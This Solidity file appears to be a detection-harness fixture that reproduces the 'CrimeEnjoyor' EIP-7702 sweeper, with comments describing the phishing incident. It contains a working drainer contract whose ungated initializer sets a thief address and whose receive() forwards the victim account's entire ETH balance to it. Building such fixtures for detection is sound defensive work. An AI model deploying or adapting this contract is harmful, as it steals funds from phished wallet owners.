// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

// ============================================================================================
// PROVENANCE
//   Fixture:   7702/crimeenjoyor  (tier b - real public incident, class-level repro)
//   Vector:    eip7702-delegation            Expected verdict: VULNERABLE
//   Incident:  Wintermute "CrimeEnjoyor" - a reusable EIP-7702 sweeper delegate that accounted
//              for the vast majority of malicious 7702 delegations observed after the Ethereum
//              Pectra upgrade (2025). A victim phished into a SET_CODE "enable smart account"
//              authorization delegates their EOA to this sweeper, which then auto-forwards ETH.
//   Verified code (rigor audit, wal C): the Etherscan-verified CrimeEnjoyor contract
//              0x710fAd1041a1013DD6C6b73C40c66B9a37f0b8b6e (solc 0.8.20) exposes `initialize(address
//              _thief)` + `destination()` + a `receive()` that FORWARDS the account's incoming ETH
//              to the stored destination. It has NO open `sweep(address)` method. The real drain is
//              therefore the EERA / receive-redirect mechanism (see ReceiveRedirectDelegate), NOT an
//              explicit sweep call - this fixture was remodeled to match the verified ABI so the
//              harness detects it the way a real delegate would be detected (ambient-receive probe),
//              not via a fabricated selector. Confidence: ABI/bytecode read from explorer-web.
//   Sources:   Wintermute "CrimeEnjoyor" analysis; Scam Sniffer reporting on 7702 drainers;
//              verified contract 0x710fAd10..b8b6e on Etherscan.
//   Source code: reference-impl authored in THIS repo (MIT); no third-party bytecode copied.
//   Honest proof level: class/mechanism (one phished delegation -> passive full drain on receipt).
// ============================================================================================

/// @title CrimeEnjoyorDelegate - the reusable, PUBLIC EIP-7702 sweeper (verified-ABI model).
/// @notice Installed as an EOA's 7702 delegate, this runs in the account's context. A phishing step
///         sets the attacker as the sweep `destination` via `initialize`; thereafter the delegate's
///         `receive` auto-forwards the account's ENTIRE ETH balance to that destination on every
///         receipt - a passive drain that needs no attacker transaction, which is what let one
///         reusable sweeper serve thousands of phished victims.
contract CrimeEnjoyorDelegate {
    address public destination;

    /// @dev Ungated initializer (the phished SET_CODE flow adopts the attacker as destination).
    ///      Mirrors the verified contract's `initialize(address _thief)`.
    function initialize(address _thief) external {
        destination = _thief;
    }

    /// @dev On any receipt, forward the account's whole ETH balance to the stored destination.
    receive() external payable {
        (bool ok,) = payable(destination).call{value: address(this).balance}("");
        require(ok, "redirect-failed");
    }
}
